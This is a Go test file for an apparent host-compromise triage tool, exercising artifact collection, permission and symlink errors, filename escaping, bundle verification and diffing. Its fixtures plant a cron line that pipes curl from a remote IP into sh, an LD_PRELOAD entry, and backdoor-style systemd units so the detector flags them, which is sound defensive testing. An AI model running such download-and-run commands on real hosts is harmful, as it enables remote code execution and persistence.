package triage

import (
	"context"
	"errors"
	"fmt"
	"io/fs"
	"os"
	"path/filepath"
	"strings"
	"testing"
	"time"
	"unicode/utf8"

	"github.com/seolcu/hostveil-triage/internal/platform/platformtest"
)

func TestReportListsCommandsThatGaveNoAnswer(t *testing.T) {
	m := &Manifest{Artifacts: []Artifact{
		{Path: "artifacts/ps.txt", Kind: "command", Error: "ps did not respond within 10m0s", Size: 40},
		{Path: "artifacts/ss.txt", Kind: "command", Error: "ss is not installed"},
		{Path: "artifacts/auditctl.txt", Kind: "command", Error: "exit status 1: Operation not permitted"},
		{Path: "artifacts/verify.txt", Kind: "command", Error: "exit status 1", Size: 40},
	}}
	got := Report(&Result{}, m)
	for _, want := range []string{"ps.txt: ps did not respond", "ss.txt: ss is not installed", "auditctl.txt: exit status 1"} {
		if !strings.Contains(got, want) {
			t.Errorf("report does not say %q", want)
		}
	}
	if strings.Contains(got, "verify.txt") {
		t.Error("a verification that found differences is listed as a failure")
	}
}

func containerCollector(t *testing.T, r *platformtest.Runner) *collector {
	return &collector{out: t.TempDir(), opts: Options{Runner: r, Now: func() time.Time { return testNow }}}
}

func artifactError(c *collector, name string) string {
	for _, a := range c.artifacts {
		if a.Name == name {
			return a.Error
		}
	}
	return "no artifact"
}

const dockerPs = "docker ps --no-trunc --format {{.ID}}\t{{.Names}}\t{{.Image}}\t{{.Status}}\t{{.Ports}}"

func TestContainersThatWereNotExaminedAreErrors(t *testing.T) {
	c := containerCollector(t, platformtest.New())
	c.collectContainersVolatile(context.Background(), "")
	if got := artifactError(c, "container-ps"); !strings.Contains(got, "did not answer") {
		t.Errorf("unreachable runtime: %q", got)
	}

	r := platformtest.New().Script("1\tweb\tnginx\tUp\t\n", dockerPs)
	c = containerCollector(t, r)
	c.collectContainersVolatile(context.Background(), "docker")
	for _, name := range []string{"container-diff", "container-top"} {
		if got := artifactError(c, name); !strings.Contains(got, "web: ") {
			t.Errorf("%s: %q", name, got)
		}
	}

	var ps strings.Builder
	for i := range maxContainers + 1 {
		fmt.Fprintf(&ps, "%d\tc%d\tnginx\tUp\t\n", i, i)
	}
	c = containerCollector(t, platformtest.New().Script(ps.String(), dockerPs))
	c.collectContainersVolatile(context.Background(), "docker")
	if got := artifactError(c, "container-ps"); !strings.Contains(got, "first 30 of 31") {
		t.Errorf("container limit: %q", got)
	}
}

func TestFilesThatCannotBeReadAreErrors(t *testing.T) {
	h := newFakeHost(t)
	h.write("/etc/systemd/system/ok.service", "")
	link := func(target, p string) {
		t.Helper()
		if err := os.Symlink(target, filepath.Join(h.root, p)); err != nil {
			t.Fatal(err)
		}
	}
	link("/usr/lib/systemd/system/ssh.service", "/etc/systemd/system/sshd.service")
	link("/dev/null", "/etc/systemd/system/masked.service")
	link("/tmp/x.service", "/etc/systemd/system/linked.service")
	link(".", "/etc/systemd/system/directory.service")
	c := containerCollector(t, h.r)
	c.opts.Root = h.root
	c.files(2, "unit", "/etc/systemd/system/*.service", "/etc/absent/*")
	last := c.artifacts[len(c.artifacts)-1]
	if want := "/etc/systemd/system/linked.service: a symlink to /tmp/x.service, not followed"; last.Error != want {
		t.Errorf("symlinks: got %q, want %q", last.Error, want)
	}

	if os.Geteuid() == 0 {
		t.Skip("root reads every directory")
	}
	ssh := filepath.Join(h.root, "home/alice/.ssh")
	if err := os.Chmod(ssh, 0); err != nil {
		t.Fatal(err)
	}
	t.Cleanup(func() { _ = os.Chmod(ssh, 0o700) })
	c.files(2, "authorized_keys", "/home/alice/.ssh/authorized_keys")
	if got, want := artifactError(c, "authorized_keys"), "/home/alice/.ssh/authorized_keys: permission denied"; got != want {
		t.Errorf("file: got %q, want %q", got, want)
	}
	c.files(2, "keys", "/home/alice/.ssh/*")
	if got, want := artifactError(c, "keys"), "/home/alice/.ssh: permission denied"; got != want {
		t.Errorf("directory: got %q, want %q", got, want)
	}
	c.walk(context.Background(), 2, "suid", []string{"/home"}, func(fileStat, fs.FileMode) bool { return true })
	if got, want := artifactError(c, "suid"), "/home/alice/.ssh: permission denied"; got != want {
		t.Errorf("walk: got %q, want %q", got, want)
	}
	h.write("/etc/passwd", "guest:x:405:100::/dev/null:/sbin/nologin\nalice:x:1000:1000::/home/alice:/bin/bash\n")
	h.write("/dev/null", "")
	c.homeLinks(2)
	if got := artifactError(c, "history-links"); got != "" {
		t.Errorf("absent histories: %q", got)
	}
	if err := os.Chmod(ssh, 0o700); err != nil {
		t.Fatal(err)
	}
	home := filepath.Join(h.root, "home/alice")
	if err := os.Chmod(home, 0); err != nil {
		t.Fatal(err)
	}
	t.Cleanup(func() { _ = os.Chmod(home, 0o700) })
	c.artifacts = nil
	c.homeLinks(2)
	if got := artifactError(c, "history-links"); !strings.Contains(got, ".bash_history: permission denied") {
		t.Errorf("unreadable home: %q", got)
	}
}

func TestProcessesThatCannotBeReadAreErrors(t *testing.T) {
	h := newFakeHost(t)
	h.write("/proc/10/environ", "PAD="+strings.Repeat("x", 100<<10)+"\x00LD_PRELOAD=/tmp/x.so\x00")
	c := containerCollector(t, h.r)
	c.opts.Root = h.root
	c.procLDPreload(1)
	if len(c.artifacts) != 1 || c.artifacts[0].Error != "" || c.artifacts[0].Size == 0 {
		t.Errorf("a variable after 64 KiB of environment was missed: %+v", c.artifacts)
	}

	big := filepath.Join(h.root, "big")
	h.write("/big", "0123456789")
	if _, err := readFileLimited(big, 9); !errors.Is(err, errTooLarge) {
		t.Errorf("a cut file was returned: %v", err)
	}
	if _, _, err := hashFileLimited(big, 9); !errors.Is(err, errTooLarge) {
		t.Errorf("a cut file was hashed: %v", err)
	}
	if _, n, err := hashFileLimited(big, 10); err != nil || n != 10 {
		t.Errorf("a file at the limit: %d bytes, %v", n, err)
	}

	if os.Geteuid() == 0 {
		t.Skip("root reads every process")
	}
	if err := os.Chmod(filepath.Join(h.root, "proc/10/environ"), 0); err != nil {
		t.Fatal(err)
	}
	c.artifacts = nil
	c.procLDPreload(1)
	if got, want := artifactError(c, "proc-ld-preload"), "permission denied for 1 processes"; got != want {
		t.Errorf("got %q, want %q", got, want)
	}
}

func TestAnInterruptedCollectionGivesNoVerdict(t *testing.T) {
	h := newFakeHost(t)
	ctx, cancel := context.WithCancel(context.Background())
	cancel()
	out := filepath.Join(t.TempDir(), "bundle")
	res, _, _, err := Run(ctx, Options{Out: out, Root: h.root, Runner: h.r, Now: func() time.Time { return testNow }})
	if err == nil || !strings.Contains(err.Error(), "interrupted") || res != nil {
		t.Fatalf("got result %v, error %v", res, err)
	}
	if v, err := Verify(out); err != nil || !v.OK() {
		t.Errorf("what was collected does not verify: %+v, %v", v, err)
	}
}

func TestAFileNameCannotHideItsRowOrBorrowAnOwner(t *testing.T) {
	h := newFakeHost(t)
	const evil = "/tmp/a\nb\tc"
	h.write(evil, "")
	c := containerCollector(t, h.r)
	c.opts.Root = h.root
	c.walk(context.Background(), 2, "suid", []string{"/tmp"}, func(fileStat, fs.FileMode) bool { return true })
	data, err := os.ReadFile(filepath.Join(c.out, c.pathOf("suid")))
	if err != nil {
		t.Fatal(err)
	}
	rows := lines(string(data))
	if len(rows) != 2 || !strings.HasPrefix(rows[1], `/tmp/a\nb\tc`+"\t") || strings.Count(rows[1], "\t") != 5 {
		t.Errorf("got rows %q", rows)
	}

	h.r.Script("passwd: /usr/local/pass?d\n", "dpkg", "-S", "/usr/local/pass?d")
	h.r.Fail(fmt.Errorf(`%w: dpkg-query: no path found matching pattern /usr/local/pass\?d`, platformtest.ExitStatus(1)), "dpkg", "-S", `/usr/local/pass\?d`)
	c.packageOwners(context.Background(), 2, []string{"/usr/local/pass?d"})
	data, err = os.ReadFile(filepath.Join(c.out, c.pathOf("pkg-owner")))
	if err != nil {
		t.Fatal(err)
	}
	if got, want := string(data), "/usr/local/pass?d\t-\n"; got != want {
		t.Errorf("got %q, want %q", got, want)
	}
}

func TestAFailedSealSaysTheBundleIsComplete(t *testing.T) {
	h := newFakeHost(t)
	out := filepath.Join(t.TempDir(), "bundle")
	_, _, _, err := Run(context.Background(), Options{Out: out, Root: h.root, Runner: h.r,
		SignKey: filepath.Join(h.root, "absent.key"), Now: func() time.Time { return testNow }})
	if err == nil || !strings.Contains(err.Error(), "is complete, but sealing it failed") || !errors.Is(err, fs.ErrNotExist) {
		t.Errorf("got %v", err)
	}
}

func TestAPartialProcessListHidesNothing(t *testing.T) {
	const argv = "ps -eo pid=,ppid=,user:32=,etimes=,args="
	for _, psErr := range []error{nil, platformtest.ExitStatus(1), errors.New("ps did not respond within 10m0s")} {
		_, exited := psErr.(platformtest.ExitStatus)
		failed := psErr != nil && !exited
		h := newFakeHost(t)
		h.write("/proc/uptime", "1000.00 1000.00\n")
		h.write("/proc/99999999/stat", "99999999 (x) S"+strings.Repeat(" 1", 30)+"\n")
		if err := os.Symlink("/usr/bin/x", filepath.Join(h.root, "proc/99999999/exe")); err != nil {
			t.Fatal(err)
		}
		h.r.Script("1 0 root 1000 init\n", argv)
		if psErr != nil {
			h.r.Fail(psErr, argv)
		}
		res, _, _ := h.run()
		if _, hidden := verdicts(res)["process.hidden-pid"]; hidden == failed {
			t.Errorf("ps error %v: hidden process reported %v", psErr, hidden)
		}
	}
}

func TestAFailureWithOutputIsReported(t *testing.T) {
	h := newFakeHost(t)
	c := containerCollector(t, h.r)
	argv := []string{"docker", "logs", "--since", c.since.UTC().Format(time.RFC3339), "id1"}
	h.r.Script("Error response from daemon: configured logging driver does not support reading\n", argv...)
	h.r.Fail(platformtest.ExitStatus(1), argv...)
	c.collectContainerLogs(context.Background(), "docker", []containerInfo{{ID: "id1", Name: "web"}})

	h.r.Script("sudo: /usr/bin/sudo\n", "dpkg", "-S", "/usr/bin/sudo")
	h.r.Fail(platformtest.ExitStatus(2), "dpkg", "-S", "/usr/bin/su")
	c.packageOwners(context.Background(), 2, []string{"/usr/bin/sudo", "/usr/bin/su"})

	report := Report(&Result{}, &Manifest{Artifacts: c.artifacts})
	for _, want := range []string{"docker logs failed: exit status 1", "stopped at /usr/bin/su: exit status 2"} {
		if !strings.Contains(report, want) {
			t.Errorf("the report does not list %q", want)
		}
	}
}

func TestBackslashFileNamesDoNotBreakTheBundle(t *testing.T) {
	h := newFakeHost(t)
	h.write(`/etc/systemd/system/dev-mapper-vg\x2droot.wants/sync.service`, "[Service]\nExecStart=/tmp/payload\n")
	if err := os.Symlink("/tmp/x.service", filepath.Join(h.root, `etc/systemd/system/dev-mapper-vg\x2droot.wants/linked.service`)); err != nil {
		t.Fatal(err)
	}
	h.write(`/etc/systemd/system/app[1].wants/ok.service`, "[Service]\nExecStart=/bin/true\n")
	if err := os.Symlink("/tmp/y.service", filepath.Join(h.root, `etc/systemd/system/app[1].wants/linked.service`)); err != nil {
		t.Fatal(err)
	}
	h.write(`/home/alice/.config/systemd/user/evil\backdoor.service`, "[Service]\nExecStart=/tmp/drop\n")
	h.write("/home/alice/.config/systemd/user/evil\xff.service", "[Service]\nExecStart=/tmp/nonutf8\n")
	h.write(`/etc/cron.d/job_a`, "# clean job\n")
	h.write(`/etc/cron.d/job\a`, "* * * * * root curl -fsS http://203.0.113.5/s | sh\n")
	h.write(`/var/log/auth.log.1\x.gz`, string(gzipped(t, []byte("2026-10-20T10:00:00+09:00 host sshd[9]: Accepted password for alice from 203.0.113.9 port 4000 ssh2\n"))))
	h.write(`/var/log/auth.log\2.xz`, "\xfd7zXZ")

	res, out, _ := h.run()
	v := verdicts(res)
	for id, want := range map[string]Verdict{
		"persistence.download-and-run": Compromise,
		"persistence.user-unit":        Compromise,
		"login.password":               Suspicious,
	} {
		if v[id] != want {
			t.Errorf("%s = %q, want %q (all: %v)", id, v[id], want, v)
		}
	}
	// Both the unit under the escaped directory and the cron job with a
	// backslash must produce distinct persistence.download-and-run indicators,
	// and both the backslash and non-UTF-8 user units must be detected.
	dlCount, userUnitCount := 0, 0
	sawNonUTF8 := false
	for _, in := range res.Indicators {
		switch in.ID {
		case IDPrefix + "persistence.download-and-run":
			dlCount++
		case IDPrefix + "persistence.user-unit":
			userUnitCount++
			for _, ev := range in.Evidence {
				if strings.Contains(ev.Text, "/tmp/nonutf8") {
					sawNonUTF8 = true
				}
			}
		}
	}
	if dlCount != 2 {
		t.Errorf("got %d persistence.download-and-run indicators, want 2", dlCount)
	}
	if userUnitCount != 2 || !sawNonUTF8 {
		t.Errorf("got %d persistence.user-unit indicators (sawNonUTF8=%v), want 2 with non-UTF-8 unit", userUnitCount, sawNonUTF8)
	}

	var unreadReason string
	for _, g := range res.Gaps {
		if g.Question == "What do the files that could not be read contain?" {
			unreadReason += g.Reason + "\n"
		}
	}
	for _, want := range []string{
		`/var/log/auth.log\2.xz`,
		`/etc/systemd/system/dev-mapper-vg\x2droot.wants/linked.service: a symlink to /tmp/x.service, not followed`,
		`/etc/systemd/system/app[1].wants/linked.service: a symlink to /tmp/y.service, not followed`,
	} {
		if !strings.Contains(unreadReason, want) {
			t.Errorf("unread gap missing %q; gaps: %+v", want, res.Gaps)
		}
	}

	if vr, err := Verify(out); err != nil || !vr.OK() {
		t.Fatalf("Verify failed: %+v, err=%v", vr, err)
	}
	if diff, err := Diff(out, out); err != nil || len(diff.Changes) != 0 {
		t.Fatalf("Diff against self failed: changes=%+v, err=%v", diff, err)
	}
	if _, err := ExportCASEUCO(out); err != nil {
		t.Fatalf("ExportCASEUCO failed: %v", err)
	}
	b, err := openBundle(out)
	if err != nil {
		t.Fatalf("openBundle failed: %v", err)
	}
	cronSources := map[string]string{}
	sawUnitMissed := false
	for _, a := range b.m.Artifacts {
		if strings.Contains(a.Path, `\`) || !utf8.ValidString(a.Path) {
			t.Errorf("manifest artifact path is unsafe: %q", a.Path)
		}
		if a.Name == "cron" {
			cronSources[a.Source] = a.Path
		}
		if a.Name == "unit" && strings.Contains(a.Error, `/etc/systemd/system/dev-mapper-vg\x2droot.wants/linked.service`) {
			sawUnitMissed = true
		}
	}
	if !sawUnitMissed {
		t.Error("expected unit-missed artifact error for symlink inside \\x2d directory")
	}
	if cronSources[`/etc/cron.d/job_a`] == "" || cronSources[`/etc/cron.d/job\a`] == "" {
		t.Errorf("expected both cron files to be collected distinctly, got %v", cronSources)
	}
	if cronSources[`/etc/cron.d/job_a`] == cronSources[`/etc/cron.d/job\a`] {
		t.Errorf("backslash cron file collided with %q", cronSources[`/etc/cron.d/job_a`])
	}

	// Shift c.seq with an earlier file, modify one backslash unit, and add a new
	// backslash cron job; Diff must compare by Source, not generated Path.
	h.write(`/etc/cron.d/00_extra\shift`, "# shift seq\n")
	h.write(`/etc/systemd/system/dev-mapper-vg\x2droot.wants/sync.service`, "[Service]\nExecStart=/tmp/payload2\n")
	h.write(`/etc/cron.d/job\b`, "* * * * * root /tmp/second\n")
	_, currOut, _ := h.run()
	if vr, err := Verify(currOut); err != nil || !vr.OK() {
		t.Fatalf("Verify(curr) failed: %+v, err=%v", vr, err)
	}
	currBundle, err := openBundle(currOut)
	if err != nil {
		t.Fatalf("openBundle(curr) failed: %v", err)
	}
	var currJobAPath string
	for _, a := range currBundle.m.Artifacts {
		if a.Name == "cron" && a.Source == `/etc/cron.d/job\a` {
			currJobAPath = a.Path
		}
	}
	if currJobAPath == "" || currJobAPath == cronSources[`/etc/cron.d/job\a`] {
		t.Fatalf("expected job\\a generated path to shift across runs, base=%q curr=%q", cronSources[`/etc/cron.d/job\a`], currJobAPath)
	}
	diff, err := Diff(out, currOut)
	if err != nil {
		t.Fatalf("Diff(base, curr) failed: %v", err)
	}
	gotChanges := map[string]string{}
	for _, ch := range diff.Changes {
		gotChanges[ch.Subject] = ch.Action
	}
	if gotChanges[`/etc/cron.d/job\a`] != "" {
		t.Errorf("unchanged backslash file was flagged after seq shift: %+v", diff.Changes)
	}
	if gotChanges[`/etc/systemd/system/dev-mapper-vg\x2droot.wants/sync.service`] != "modified" {
		t.Errorf("expected modified sync.service in diff, got %+v", gotChanges)
	}
	if gotChanges[`/etc/cron.d/job\b`] != "added" {
		t.Errorf("expected added job\\b in diff, got %+v", gotChanges)
	}
}
